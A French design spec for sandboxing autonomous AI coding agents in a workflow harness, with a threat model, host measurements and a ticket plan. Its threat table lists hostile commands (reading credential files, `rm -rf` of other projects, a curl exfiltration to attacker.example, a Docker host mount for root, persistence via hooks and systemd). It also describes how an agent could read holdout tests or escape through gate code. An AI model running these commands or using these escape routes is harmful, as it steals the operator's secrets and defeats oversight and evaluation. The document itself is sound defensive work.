# Sandbox des agents des workflows

**Statut :** proposition — 4 arbitrages tranchés le 2026-12-02 (Q4, Q8, Q10, Q11), 7 en attente du spike #63
**Portée :** Kit (`.t3/workflows/`, `harness/`, `templates/project-base/`, `docs/`) et prérequis d'hôte (hors dépôt)
**Décisions liées :** ADR 0001 (harness indépendant du moteur), ADR 0002 (garde-fous et levée humaine), ADR 0012 (gate PR), ADR 0015 (preuves et guardrails), ADR 0016 (rayon fermé) ; spec `2026-11-27-contrat-capacites-harness-design.md`

---

## Problème

Les workflows autonomes lancent des agents avec `runtimeMode: "full-access"` :

- `.t3/workflows/ticket-to-pr.ts:52` pour `implement`, `gate-fix`, `verify`, `review` et leurs corrections ;
- `.t3/workflows/weekly-retro.ts:48` pour l'analyse de la rétro ;
- `dispatch` démarre ces runs via `core.startTicketRun` (`harness/core.ts:925`), donc le `dispatch.wip: 2` de `maisonnee` hérite du même mode.

T3 Code 0.1.13 lance lui-même le CLI du provider, en tant qu'utilisateur `dev`, avec les droits de cet utilisateur. Les `deny` de `templates/project-base/.claude/settings.json` ne s'appliquent qu'à Claude Code ; OpenCode et Antigravity ne les lisent pas. Un run peut donc lire `~/.ssh`, `~/.config/gh/hosts.yml`, `~/.local/share/opencode/auth.json`, `~/.claude/.credentials.json`, `~/data` ou les artefacts d'autres runs, écrire hors de son worktree, et joindre n'importe quelle destination réseau. Il peut aussi lancer Docker : `dev` appartient au groupe `docker`, ce qui équivaut à root sur l'hôte.

Le sandboxing des agents est passé en **Adopt** dans le Thoughtworks Technology Radar vol. 35. C'est le prérequis annoncé des builds de nuit et des scénarios « holdout » : sans frontière, un agent peut lire les tests cachés ou les artefacts d'évaluation, et le résultat d'un holdout ne prouve plus rien.

Le dépôt ne contient aujourd'hui ni politique de sandbox, ni preuve d'isolation. `grep -rn "holdout\|sandbox"` ne trouve que des mentions de « sandbox » de services externes dans les skills et les templates. Ce document décrit la frontière à construire, les options, et les tickets — il n'implémente rien.

## Menaces concrètes

Les chemins ci-dessous sont accessibles depuis un processus `dev` ordinaire ; les mesures de la section suivante le prouvent.

| # | Menace | Attaque concrète | Effet |
| :--- | :--- | :--- | :--- |
| M1 | Lecture de secrets | `cat ~/.local/share/opencode/auth.json`, `cat ~/.claude/.credentials.json`, `gh auth token`, `cat ~/.t3/service.env` | Vol de jetons fournisseur ou forge ; l'agent agit avec l'identité de l'humain |
| M2 | Lecture de données et d'autres travaux | `ls ~/data`, `cat ~/.t3/userdata/statev2.sqlite`, `find ~/.t3/worktrees -name '*.patch'`, `cat ~/.local/state/home-repo/runs/*/verify/*.log` | Bases, secrets d'exploitation, travaux d'autres tickets, preuves et artefacts de runs |
| M3 | Écriture hors worktree | `rm -rf ~/workspace/<autre-projet>`, écriture dans `~/.claude/settings.json`, `~/.t3/workflows/*.ts`, `~/.local/bin/*`, `~/.config/systemd/user/*` | Sabotage, persistance, exécution ultérieure hors du run |
| M4 | Réseau sortant | `curl -X POST --data-binary @/tmp/leak https://attacker.example` | Exfiltration ; aucun allowlist aujourd'hui, la mesure montre un `egress-ok` par défaut |
| M5 | Socket Docker / root | `docker run --rm -v /:/host:ro alpine ls /host/home/dev/.ssh`, ou `--privileged` | Root sur l'hôte depuis le conteneur ; le groupe `docker` est équivalent à root |
| M6 | Code hors sandbox | Le gate exécute `just check` sur l'hôte (`harness/core.ts:547`) ; l'agent écrit un test ou un script qui lit un sentinelle, et ce code tourne **après** l'agent, sans sandbox | Le sandbox du seul processus agent ne suffit pas : il faut aussi sandboxer le gate |
| M7 | Contamination holdout | Les tests cachés, les correctifs de référence ou les artefacts d'évaluation sont sur le même hôte ; l'agent les lit ou les modifie | Le holdout mesure la mémorisation, pas la capacité ; le build de nuit devient non concluant |
| M8 | Persistance | Écriture dans `~/.bashrc`, `~/.config/systemd/user/`, `~/.config/opencode/opencode.json`, ou un hook Git du dépôt principal | L'agent revient au run suivant, ou fait exécuter du code par l'humain |

Deux précisions importantes :

- **Le `.claude/settings.json` n'est pas une frontière.** Sa liste `deny` couvre `**/.env`, `**/*.pem`, `**/*.key` et quelques commandes, mais ni `~/.ssh`, ni `~/data`, ni les autres worktrees, ni le socket Docker. Et elle n'est lue que par Claude Code.
- **Le gate est du code de l'agent.** Un test ajouté par l'agent est exécuté par `just check` sur l'hôte. Sandboxer `implement` sans sandboxer `core.runGate` laisse une exécution arbitraire hors frontière (voir #65).

## Invariants attendus

Un run sandboxé doit satisfaire ces invariants, observables par des sentinelles :

- **I1 — Un seul arbre inscriptible :** le worktree du run. Toute écriture hors de lui échoue (`EACCES` ou `EROFS`).
- **I2 — Secrets hors de portée :** `~/.ssh`, `~/.config/gh`, `~/.t3`, `~/.claude/.credentials.json`, `~/.local/share/opencode/auth.json` et `~/data` ne sont pas lisibles — sauf le strict fichier d'authentification du provider, s'il est indispensable au CLI, et alors en lecture seule.
- **I3 — Pas de socket de contrôle :** `/var/run/docker.sock`, `/run/containerd/containerd.sock`, `/run/user/1000/systemd/private` et les sockets de l'hôte ne sont pas accessibles.
- **I4 — Réseau maîtrisé :** pas de LAN, pas de métadonnées cloud (`169.254.169.254`), et seules les destinations déclarées sont joignables (ou, à défaut, le réseau est explicitement déclaré non isolé).
- **I5 — Toolchain intacte :** `just guard && just check` et `just verify` fonctionnent dans la frontière, avec les caches (`pnpm`, `uv`, `bun`, Playwright) et sans réinstaller les dépendances à chaque run.
- **I6 — T3 reste le moteur :** T3 lance le CLI, journalise les étapes, reprend les threads et les `ask`. La sandbox ne remplace pas T3 et ne duplique pas son état.
  *Révisé par ADR 0019 (proposé) : T3 reste le moteur ; la cage est fournie par l'exécuteur externe (Sandcastle) et ne duplique pas l'état de T3.*
- **I7 — Prouvé, pas déclaré :** un canari échoue si une sentinelle est lisible ou inscriptible. Un `runtimeMode` n'est pas une preuve.

## Mesures sur la machine (2026-12-02)

Mesures non destructives, exécutées sur le VPS (`Linux 6.8.0-149-generic`, `aarch64`). Les commandes sont reproductibles ; les sorties sont citées telles quelles.

### 1. Outils présents

```console
$ for c in bwrap podman docker firejail nsjail unshare systemd-run; do printf '%-12s ' "$c"; command -v "$c" || echo "-"; done
bwrap        -
podman       -
docker       /usr/bin/docker
firejail     -
nsjail       -
unshare      /usr/bin/unshare
systemd-run  /usr/bin/systemd-run

$ docker --version
Docker version 29.10.0, build fdd4b8e
$ unshare --version
unshare from util-linux 2.39.3
```

`bubblewrap`, `podman` et `firejail` sont absents. Les candidats APT existent (`bubblewrap 0.9.0-1ubuntu0.3`, `podman 4.9.3+ds1-1ubuntu0.2`, `firejail 0.9.72-2ubuntu3`) mais rien n'a été installé : ce livrable est une spec.

### 2. L'utilisateur agent est root via Docker

```console
$ id
uid=1000(dev) gid=1000(dev) groups=1000(dev),27(sudo),100(users),987(ollama),988(docker)

$ ls -l /var/run/docker.sock
srw-rw---- 1 root docker 0 Nov 17 23:01 /var/run/docker.sock
```

Un conteneur peut monter l'hôte entier, même sans `--privileged` :

```console
$ docker run --rm --network none -v /:/host:ro --entrypoint sh postgres:16-alpine \
    -c 'ls /host/home/dev/.ssh; ls /host/home/dev/data | head -4'
authorized_keys
archon
backups
cookout
dokploy
```

Et `--privileged` fonctionne, donc le groupe `docker` est bien équivalent à root :

```console
$ docker run --rm --network none --privileged --entrypoint sh postgres:16-alpine \
    -c 'echo privileged-ok; ls /dev | head -3'
privileged-ok
autofs
bsg
btrfs-control
```

Conséquence : **toute sandbox qui laisse le socket Docker accessible ne sandboxe rien.** Et tant que `dev` est dans le groupe `docker`, un chemin oublié suffit à reprendre root.

### 3. Les user namespaces sont bloqués par AppArmor

```console
$ sysctl kernel.apparmor_restrict_unprivileged_userns
kernel.apparmor_restrict_unprivileged_userns = 1

$ unshare --user --map-root-user true
unshare: write failed /proc/self/uid_map: Operation not permitted
```

C'est le comportement par défaut d'Ubuntu 24.04. Bubblewrap, qui a besoin d'un user namespace non privilégié, échoue donc avant même de monter quoi que ce soit. Test avec le binaire `bubblewrap 0.9.0` extrait du `.deb` dans `/tmp/opencode` (non installé) :

```console
$ /tmp/opencode/bwrap/usr/bin/bwrap --version
bubblewrap 0.9.0

$ cd <worktree> && /tmp/opencode/bwrap/usr/bin/bwrap \
    --ro-bind / / --tmpfs "$HOME" --bind "$PWD" "$PWD" --chdir "$PWD" \
    -- ls "$HOME/.ssh"
bwrap: setting up uid map: Permission denied
$ echo $?
1
```

La commande demandée échoue — mais **pas pour la bonne raison** : elle échoue avant d'exécuter `ls`, donc elle ne prouve pas que `~/.ssh` est masqué. Le paquet Ubuntu `bubblewrap 0.9.0-1ubuntu0.3` ne fournit pas de profil AppArmor (`dpkg-deb -c` ne montre que le binaire, les docs et les complétions). Claude Code 2.1.332 le dit explicitement dans son binaire : « Add bubblewrap's AppArmor profile … or run `sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0` ». Aucune des deux actions n'est faite ici : elles sont des décisions d'hôte (voir « Arbitrages humains »).

### 4. systemd utilisateur ne sait pas sandboxer le système de fichiers

```console
$ systemd-run --user --scope --quiet -p ProtectHome=tmpfs -p PrivateTmp=yes -- /bin/sh -c true
Unknown assignment: ProtectHome=tmpfs
$ systemd-run --user --scope --quiet -p ReadOnlyPaths=/home/dev/.ssh -- /bin/sh -c true
Unknown assignment: ReadOnlyPaths=/home/dev/.ssh
```

T3 enveloppe déjà chaque agent dans un scope utilisateur (`systemd-run --user --scope --slice=app-t3code-agents-…`, observé dans `ps`). Ce scope donne le cgroup et le nettoyage des processus, pas la frontière de fichiers. Les propriétés `ProtectHome`, `ReadOnlyPaths`, `PrivateTmp` sont réservées aux services système. Les utiliser demanderait un service système et donc une décision d'hôte.

### 5. Le worktree seul ne suffit pas à faire tourner Git

Un worktree Git n'est pas autonome : `.git` est un fichier qui pointe vers le dépôt principal.

```console
$ cat .git
gitdir: /home/dev/workspace/agent-kit/.git/worktrees/docs-spec-agent-sandbox-62dae48617a90bf6
```

Dans un conteneur qui ne monte que le worktree :

```console
$ docker run --rm --network none -w /w \
    -v <worktree>:/w --entrypoint sh dokploy/dokploy:latest -c 'git status'
fatal: not a git repository: /home/dev/workspace/agent-kit/.git/worktrees/docs-spec-agent-sandbox-62dae48617a90bf6
```

Avec le dépôt principal monté en lecture seule, `git status` et `git log` marchent (uid 1000), mais pas le commit :

```console
$ docker run --rm --network none --user 1000:1000 -e HOME=/tmp/home -w /w \
    -v <worktree>:/w -v /home/dev/workspace/agent-kit/.git:/home/dev/workspace/agent-kit/.git:ro \
    --entrypoint sh dokploy/dokploy:latest -c 'git log --oneline -1; git commit -m probe --no-verify'
fatal: Unable to create '/home/dev/workspace/agent-kit/.git/worktrees/…/index.lock': Read-only file system
```

Conséquence pour la spec : le montage doit inclure le gitdir du worktree **et** le `.git` commun en écriture (objets, refs, index). Ce `.git` commun contient `hooks/` et `config` ; s'ils sont inscriptibles, l'agent peut y poser un hook qui s'exécutera plus tard hors sandbox. Le montage doit donc être chirurgical : `.git` en écriture, mais `hooks/` et `config` en lecture seule.

### 6. Le réseau est ouvert par défaut

```console
$ docker run --rm --entrypoint sh postgres:16-alpine \
    -c 'wget -q -T 3 -O /dev/null https://example.com && echo egress-ok || echo egress-blocked'
egress-ok

$ docker run --rm --network none --entrypoint sh postgres:16-alpine \
    -c 'wget -q -T 3 -O /dev/null https://example.com && echo egress-ok || echo egress-blocked'
egress-blocked
```

Un namespace réseau sans route suffit à couper l'egress ; il faut ensuite un proxy allowlist pour laisser passer les API des providers (#66). Le démarrage d'un conteneur coûte 0,75 à 1,17 s sur cette machine (`docker run --rm --entrypoint /bin/true postgres:16-alpine`, trois mesures : 1,17 s, 0,85 s, 0,75 s).

### 7. Aucune image « agent dev » prête

L'image de dev de `maisonnee` a Bun mais ni Git, ni Just, ni pnpm, ni uv :

```console
$ docker run --rm --network none --entrypoint sh maisonnee-dev-wp1mkh:latest \
    -c 'id; bun -v; git --version; just --version; pnpm -v; uv --version'
uid=1000(bun) gid=1000(bun) groups=1000(bun)
1.4.5
sh: 1: git: not found
sh: 1: just: not found
sh: 1: pnpm: not found
sh: 1: uv: not found
```

Les caches de l'hôte sont gros et nécessaires à `just check` : `~/.local/share/pnpm` 3,7 G, `~/.cache/uv` 641 M, `~/.cache/pnpm` 136 M : les remonter est indispensable, ou il faut construire une image par stack.

### 8. Claude Code a une sandbox native, mais pas disponible ici

```console
$ claude --version
2.1.332 (Claude Code)
```

Le binaire contient : « To sandbox sessions, set `sandbox.enabled` to true in settings. » et, en cas d'échec : « Add bubblewrap's AppArmor profile … or run `sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0` … then restart Claude Code ». `claude doctor` répond « No installation issues found », mais ne teste pas la sandbox. Comme `bwrap` est absent et que les user namespaces sont bloqués, l'option native n'est pas utilisable en l'état. Elle reste la plus simple **pour les rôles Claude uniquement** si l'hôte est préparé.

### 9. T3 n'expose pas de point d'insertion de sandbox

T3 0.1.13 lance les CLI lui-même. La ligne observée pour un agent Claude :

```text
/home/dev/.local/bin/claude … --permission-mode=bypassPermissions \
  --dangerously-skip-permissions … --add-dir=… --settings {...}
```

Les valeurs de `runtimeMode` connues de T3 sont `read-only`, `approval-required`, `workspace-write` et `full-access` ; ce sont des politiques de permission du provider, pas des frontières de système de fichiers. `ProviderInstanceConfig` ne contient que `environment` (pas de `command`, `binary` ou `args`) : on ne peut pas déclarer un wrapper de provider dans `settings.json`. Les workflows ne passent que `workspace` et `runtimeMode` à `T3.agent(...)`. Il faudra soit un shim sur le `PATH` (fragile, il affecte aussi les sessions interactives), soit un hook T3 en amont, soit un environnement lié (voir options). C'est l'objet du #63.

### 10. Ce qui est lisible aujourd'hui

```console
$ stat -c '%A %U:%G %n' /home/dev/.ssh /home/dev/.config/gh/hosts.yml \
    /home/dev/.claude/.credentials.json /home/dev/.local/share/opencode/auth.json \
    /home/dev/.t3/service.env /home/dev/.t3/userdata/statev2.sqlite
drwx------ dev:dev /home/dev/.ssh
-rw------- dev:dev /home/dev/.config/gh/hosts.yml
-rw------- dev:dev /home/dev/.claude/.credentials.json
-rw------- dev:dev /home/dev/.local/share/opencode/auth.json
-rw------- dev:dev /home/dev/.t3/service.env
-rw-r--r-- dev:dev /home/dev/.t3/userdata/statev2.sqlite
```

Tous ces fichiers sont lisibles par le processus agent (même utilisateur). `~/.local/state/home-repo` pèse 73 Mo d'artefacts de runs, et `~/.t3/userdata/statev2.sqlite` 350 Mo. `~/data` contient `dokploy`, `maisonnee-dev`, `mentalow`, etc. Le fait que `/home/dev` soit `drwxr-x---` ne protège de rien : l'agent est `dev`.

## Options comparées

| Option | Ce qui est isolé | Coût | Compatibilité T3 qui lance le CLI | Impact sur `just check` | Réversibilité |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **A. bubblewrap** (par processus) | FS (bind ro, tmpfs HOME, worktree rw), PID, IPC, UTS ; réseau seulement avec netns + proxy ; sockets masqués | Binaire + profil AppArmor ; ms par commande | Aucun hook natif ; wrapper sur le `PATH` ou hook T3 à obtenir | Toolchain de l'hôte intacte ; monter caches + `.git` commun ; pas d'image | Élevée (un flag) |
| **B. Conteneur rootless par run** | Tout : FS, réseau, PID, user, seccomp, AppArmor ; pas de socket Docker | Image par stack (Go, Node, Bun, Python, navigateurs) ; 0,75–1,2 s de démarrage | T3 doit lancer le CLI **dans** le conteneur : wrapper ou environnement lié | Il faut une image à parité avec l'hôte, ou monter les caches ; `verify` (port, Playwright) plus complexe | Moyenne (image + wrapper) |
| **C. firejail** | FS (whitelist), réseau, seccomp ; pas besoin d'userns | Binaire setuid root, profils à maintenir, surface d'attaque setuid | Wrapper par CLI | Whitelists de caches et de `.git` à écrire | Moyenne |
| **D. Sandbox natif des CLI** | Uniquement les commandes que le CLI décide de sandboxer ; dépend du moteur | Faible pour Claude ; nul pour OpenCode/Antigravity | Le plus compatible : T3 ne change rien | Claude seulement ; `bwrap` + AppArmor requis ; `allowUnsandboxedCommands` reste vrai par défaut | Élevée |
| **E. Runtime managé** (environnement T3 lié, VM dédiée, sandbox cloud) | Tout, sur une autre machine ; aucun secret de l'hôte | Infra, synchronisation, latence, coût ; T3 `environment` existe déjà | Native si l'environnement est un serveur T3 lié ; sinon wrapper | `just check` tourne dans l'environnement ; parité d'image à maintenir | Élevée |
| **F. Statu quo + politiques** (`runtimeMode` réduit, `deny`) | Rien au niveau OS ; seulement les outils que le CLI applique | Nul | Totale | Aucun | Nul (ce n'est pas une frontière) |

### A. bubblewrap

**Isolé :** avec `--ro-bind / / --tmpfs /home/dev` puis des binds explicites, l'agent ne voit que le worktree en écriture, les caches et le gitdir. `--unshare-pid` cache les processus de l'hôte, `--unshare-ipc` et `--unshare-uts` ferment les canaux annexes. `--unshare-net` coupe le réseau, mais coupe aussi l'appel au modèle : il faut un proxy (#66) ou accepter un réseau non isolé et le déclarer.

**Coût :** installer `bubblewrap` et un profil AppArmor (ou passer le sysctl, moins sûr). Wrapper chaque provider. Surcoût par commande de l'ordre de la milliseconde, contre ~1 s pour un conteneur.

**Compatibilité T3 :** c'est le point dur. T3 ne sait pas déclarer un wrapper. Trois voies : (a) un shim `~/.local/bin/claude` qui `exec bwrap … claude` — il s'applique aussi aux sessions interactives, donc il doit être conditionnel (worktree sous `.t3/worktrees`, variable d'environnement T3) ; (b) un hook fourni par T3 en amont ; (c) un environnement lié. Le #63 doit trancher par la mesure, pas par l'intuition.

**Impact `just check` :** faible si le sandbox enveloppe le processus agent **et** les commandes du harness. Le worktree est rw, le `.git` commun rw avec `hooks/` et `config` ro, les caches rw. `node`, `bun`, `pnpm`, `uv`, `just` viennent de l'hôte. Playwright a besoin de `~/.cache/ms-playwright` (à monter) et parfois de `/dev/shm` (bwrap le monte). Un test qui a besoin d'un port (`just verify`) reste dans le même namespace réseau que l'hôte si on ne coupe pas le réseau ; sinon il faut un proxy et un port forwarding.

**Réversibilité :** élevée. Un champ `sandbox.kind` dans `harness.json`, un wrapper, et le comportement revient à `none`.

### B. Conteneur rootless par run

**Isolé :** le conteneur est la frontière : pas de socket Docker, pas de `~`, pas de `~/data`, réseau `none` ou proxy, seccomp et AppArmor. C'est la seule option qui donne une frontière **uniforme** quel que soit le CLI, sans dépendre de ses bugs de sandbox.

**Coût :** il faut une image par stack avec Git, Just, Node/Bun, pnpm, uv, navigateurs Playwright, et les binaires des providers. L'image `maisonnee-dev` actuelle ne suffit pas (mesure §7). Démarrage 0,75–1,2 s, acceptable pour un run de plusieurs minutes. Podman rootless n'est pas installé et `/etc/subuid` / `/etc/subgid` sont à provisionner ; Docker rootful existant n'est pas une option de sandbox (groupe `docker` = root).

**Compatibilité T3 :** T3 doit lancer le CLI dans le conteneur. Aucune option native ; il faut un wrapper (même problème qu'A) ou un environnement lié. Le CLI doit garder son stdio JSON, ses sessions (`--resume`), ses `--add-dir` et ses MCP. Un `docker exec -i` ou un `podman run -i` peut préserver stdio, mais les sessions et les chemins absolus doivent être montés à l'identique.

**Impact `just check` :** il faut soit une image à parité, soit monter les caches de l'hôte. Les dépendances `node_modules` du worktree sont dans le worktree (rwor). `just verify` qui démarre l'app et Playwright est plus délicat (ports, `/dev/shm`, navigateurs). C'est faisable, mais c'est un vrai produit à maintenir.

**Réversibilité :** moyenne. Une image et un wrapper à versionner ; le retour à `none` est simple, mais l'image reste une dette.

### C. firejail

**Isolé :** FS par whitelist, réseau, seccomp ; pas besoin d'userns non privilégié, donc compatible avec l'AppArmor actuel. C'est son seul avantage décisif sur bubblewrap.

**Coût :** binaire setuid root, profils par CLI, surface d'attaque setuid, CVE historiques. Il faut maintenir des profils pour Claude, OpenCode et Antigravity, et pour chaque outil du gate.

**Compatibilité T3 :** même problème de wrapper. `firejail -- <cli>` est un `exec` simple, donc un shim fonctionne comme pour bwrap.

**Impact `just check` :** les whitelists doivent inclure les caches, le `.git`, `/tmp`, les binaires de l'hôte. Plus fragile que bwrap, qui part de `/` en lecture seule et n'ouvre que ce qu'il faut.

**Réversibilité :** moyenne (retirer le paquet setuid, les profils).

### D. Sandbox natif des CLI

**Isolé :** ce que le CLI applique à ses commandes. Claude Code 2.1.332 a une vraie sandbox bubblewrap avec `sandbox.enabled`, `allowWrite`, `deny` réseau, et un mode `allowUnsandboxedCommands` (vrai par défaut : l'agent peut demander à sortir). OpenCode 2.4.2 n'a pas d'équivalent OS ; Antigravity non plus.

**Coût :** faible pour Claude, nul pour les autres. Mais il faut préparer l'hôte (bwrap + AppArmor) et accepter une couverture partielle.

**Compatibilité T3 :** excellente pour Claude, puisque T3 lance le CLI sans changement. C'est la seule option qui ne demande **aucun** hook T3.

**Impact `just check` :** la sandbox de Claude s'applique aux commandes Bash de l'agent, pas au `runGate` du harness. Il faut donc de toute façon une autre solution pour le gate. Et elle ne couvre pas OpenCode, qui est l'exécuteur principal (`opencode-go/deepseek-v4.1-flash`).

**Réversibilité :** élevée (un réglage).

### E. Runtime managé

**Isolé :** tout, sur une autre machine ou une VM. Aucun secret de l'hôte, aucun socket, aucun worktree voisin. C'est la seule option qui protège aussi contre une évasion du sandbox local (bug de bwrap, noyau, Docker).

**Coût :** une machine ou une VM à provisionner, un serveur T3 lié (`t3 environment link`), la synchronisation du dépôt et des artefacts, la latence. Pour les holdouts et les builds de nuit, c'est le bon niveau ; pour chaque PR, c'est probablement trop.

**Compatibilité T3 :** native si l'environnement est un serveur T3 (T3 sait lister et lier des environnements). Le projet doit exister sur l'environnement, et `just check` doit y tourner avec la même image.

**Impact `just check` :** entier, mais dans l'environnement. Il faut maintenir l'image et les secrets (tokens) de l'environnement.

**Réversibilité :** élevée (délier l'environnement), mais l'infra reste.

### F. Statu quo + politiques

`runtimeMode: "read-only"` ou `approval-required` réduit ce que le CLI accepte de faire, mais ne crée aucune frontière : un `Bash` autorisé lit tout, et un agent qui obtient une approbation humaine peut sortir. Les `deny` de `.claude/settings.json` sont utiles en défense en profondeur, pas comme preuve. Cette option ne répond à aucun des invariants I1–I4.

## Recommandation

**Cible recommandée : A (bubblewrap) pour les runs de PR, avec B (conteneur rootless) en repli si le point d'insertion T3 n'est pas obtainable, et E (environnement lié) pour les holdouts et les builds de nuit.**

Pourquoi A d'abord :

1. **Pas de duplication de toolchain.** Le `just check` du projet continue d'utiliser Node, Bun, pnpm, uv et Just de l'hôte, avec les caches existants (3,7 G de pnpm, 641 M d'uv). Une image par stack (B) est un produit à maintenir, et l'image `maisonnee-dev` actuelle ne contient même pas Git.
2. **Coût de démarrage négligeable** (millisecondes) contre 0,75–1,2 s par conteneur, pour des runs qui enchaînent beaucoup de commandes.
3. **La frontière est exprimable en une commande** et se prouve par des sentinelles. Elle couvre FS, PID, IPC et sockets, qui sont les menaces M1–M3, M5 et M8.
4. **Réversibilité immédiate** : `sandbox.kind: "none"` dans `harness.json` et le comportement actuel revient.

Pourquoi pas A seul :

- **Le réseau n'est pas isolé par bwrap sans proxy.** `--unshare-net` coupe l'appel au modèle. Il faut un proxy allowlist (#66) ou déclarer explicitement `network: "open"`. Sans cela, I4 n'est pas satisfait et l'exfiltration reste possible si un secret est lisible.
- **Le point d'insertion T3 n'existe pas.** C'est le risque principal. Le #63 est un spike qui doit répondre par la mesure : shim `PATH` conditionnel, hook T3, ou environnement lié. Si la réponse est « aucun point d'insertion propre », B ou E deviennent la cible, pas un shim non documenté.
- **Le gate doit être sandboxé séparément.** `core.runGate` exécute du code écrit par l'agent. Le #65 doit envelopper `just guard` et `just check` dans la même frontière. Sans cela, la sandbox de l'agent est cosmétique.
- **Les credentials du provider restent lisibles par l'agent** (il en a besoin pour appeler le modèle). C'est une limite assumée : la sandbox protège les **autres** secrets et l'hôte, pas le jeton du provider contre lui-même. La réponse durable est un jeton courte durée ou un proxy de credentials (question ouverte).

Séquencement :

1. **T1 — Contrat `sandbox` + préflight fail-closed** (#62). Aucune frontière, mais un refus explicite : un projet qui déclare `sandbox.required: true` ne démarre pas si le sandbox n'est pas disponible. Les projets existants restent en `none` avec un avertissement.
2. **T2 — Spike T3** (#63). Prouver ou réfuter le point d'insertion avant d'écrire le wrapper.
3. **T3 — Wrapper bwrap du processus agent et des commandes du run** (#64), après T1 et T2.
4. **T4 — Gate et `ci-setup` dans la même frontière** (#65), en parallèle de T3 dès que le runner existe.
5. **T5 — Réseau allowlist** (#66), après T3.
6. **T6 — Canaris sentinelles et déploiement sur `maisonnee`** (#67), après T3/T4.

**Tant que T6 n'est pas vert, aucun document ne doit dire qu'un run est sandboxé.** Le `runtimeMode: "full-access"` peut rester (il est nécessaire au travail autonome), mais il doit être accompagné de `sandbox.kind` et d'un préflight qui échoue si la frontière manque.

### Ce que la recommandation ne fait pas

- Elle ne prétend pas que `runtimeMode: "read-only"` est une sandbox.
- Elle ne remplace pas `.claude/settings.json` : les `deny` restent utiles, mais uniquement pour Claude.
- Elle ne décide pas d'installer bwrap, de retirer `dev` du groupe `docker`, ni de choisir un shim `PATH` : ce sont des arbitrages humains (section suivante).
- Elle ne traite pas les holdouts : un holdout sur le même hôte reste lisible par un agent non sandboxé. Une fois T3/T4 verts, un holdout peut vivre dans le même espace **si** les sentinelles prouvent I1–I3 ; sinon il faut E.

## Découpage en tickets

Les tickets vivent sur GitHub Issues, conformément à `docs/agents/issue-tracker.md` (`harness.json` → `tickets.kind: "github"`). L'issue parente est [#57](https://github.com/Aubi0ne/agent-kit/issues/57) ; seul le spike [#63](https://github.com/Aubi0ne/agent-kit/issues/63) est labellisé `ready-for-agent` (2026-12-02), [#62](https://github.com/Aubi0ne/agent-kit/issues/62) a sa PR (#74) et les autres restent bloqués par leurs dépendances.

| Ticket | Titre | Dépend de | Preuve principale |
| :--- | :--- | :--- | :--- |
| [#62](https://github.com/Aubi0ne/agent-kit/issues/62) | Contrat `sandbox` dans `harness.json` + préflight fail-closed | — | `tests/core.test.ts` + `just check-contract` sur fixtures |
| [#63](https://github.com/Aubi0ne/agent-kit/issues/63) | Spike : point d'insertion d'un wrapper de provider dans T3 | — | `tests/t3-sandbox-hook.test.sh` + `ps` |
| [#64](https://github.com/Aubi0ne/agent-kit/issues/64) | Wrapper bwrap du processus agent et des commandes du run | #62, #63 | sentinelles `~/.ssh`, `~/data`, socket Docker, écriture hors worktree |
| [#65](https://github.com/Aubi0ne/agent-kit/issues/65) | `just guard`, `just check` et `ci-setup` dans la même frontière | #62, #64 | fixture `just check` qui lit un sentinelle → échec |
| [#66](https://github.com/Aubi0ne/agent-kit/issues/66) | Réseau : allowlist et proxy par run | #64 | `curl` vers un hôte non listé échoue ; API du provider passe |
| [#67](https://github.com/Aubi0ne/agent-kit/issues/67) | Canaris sentinelles et déploiement sur `maisonnee` | #64, #65 | un agent `implement` reçoit `EACCES` sur le sentinelle hors worktree |

## Arbitrages humains (à ne pas trancher par un agent)

Source : commentaire d'arbitrage du 2026-12-02 sur [#57](https://github.com/Aubi0ne/agent-kit/issues/57#issuecomment-7361986), après challenge des recommandations par Orchestrator (Neon) et vérification des faits sur le VPS. Les numéros sont ceux de cette section ; le commentaire ajoute une question Q11 absente à l'origine (voir plus bas).

**Tranchés (décision humaine, 2026-12-02) :**

- **Q4 — Périmètre réseau.** Aucune route vers le loopback, le LAN, le Tailnet ni les réseaux Docker dès le départ (`127.0.0.0/8`, `10/8`, `172.16/12`, `192.168/16`, `100.64/10`, `169.254/16`). La liste des destinations Internet autorisées est portée par [#66](https://github.com/Aubi0ne/agent-kit/issues/66). Raison : une sandbox qui n'isole que les fichiers peut encore appeler les ~25 services locaux (T3, OpenCode, Dokploy, Hermes…) et en ressortir.
- **Q8 — Réseau du gate.** `just check` tourne sans réseau par défaut (`--unshare-net` ou équivalent), avec une exception déclarée explicitement par projet. `ci-setup` reste hors de cette règle.
- **Q10 — Engagement de temps.** Les builds de nuit et les holdouts sont bloqués tant que les canaris de [#67](https://github.com/Aubi0ne/agent-kit/issues/67) ne sont pas verts. Les runs manuels et supervisés continuent.
- **Q11 — agent-kit (ajoutée).** Démarrage manuel, pas de `## Dispatch` : `startTicketRun` ne transmet pas `allowGuardChanges`, `concurrency: 2` est commun à tous les projets (un run en attente occupe un emplacement de `maisonnee`), et sans sandbox un agent peut modifier les workflows liés dans `~/.t3/workflows/`.

**En attente du spike [#63](https://github.com/Aubi0ne/agent-kit/issues/63) (orientation, pas décision) :**

1. **bubblewrap + profil AppArmor ?** Orientation : oui si le profil est maintenable ; le spike et l'installation restent des décisions d'hôte. L'alternative `sysctl kernel.apparmor_restrict_unprivileged_userns=0` affaiblit **tous** les processus de l'hôte.
2. **Retirer `dev` du groupe `docker` ?** Orientation : utilisateur Unix dédié `t3-agent`, hors `docker` et `sudo`, lancé par un service système.
3. **Point d'insertion T3 ?** Spike #63. Fait mesuré : T3 utilise **un seul** `opencode serve` pour toutes ses sessions (port 35949), distinct de celui d'OpenChamber.
5. **Credentials du provider.** Orientation : jeton LLM accepté dans la frontière ; `~/.config/gh` exclu dès [#64](https://github.com/Aubi0ne/agent-kit/issues/64).
6. **Où vivent les holdouts ?** Orientation : environnement séparé ou utilisateur distinct, pas seulement le même hôte.
7. **Quelles stacks d'abord ?** Orientation : le kit (sans dépendances), puis `maisonnee` aussitôt.
9. **Coût d'un conteneur par run ?** Orientation : plutôt un serveur T3 lié en Podman rootless qu'un conteneur par run.

**Constat à traiter (#63, AC-R4) :** la configuration `~/.config/opencode/opencode.json` charge les MCP `postgres` (`docker exec` dans les bases) et `sqlite` (parcours de `/home/dev`) pour tous les runs autonomes. Le spike doit proposer comment ne pas les charger dans un run.

## Stratégie de tests et vérification

- **Tests unitaires (`tests/core.test.ts`, `tests/sandbox.test.ts`)** : construction de l'argv bwrap (chemins, ordre des binds, masques), préflight `sandbox.required`, refus d'un `kind` sans implémentation. Aucun réseau, aucun modèle.
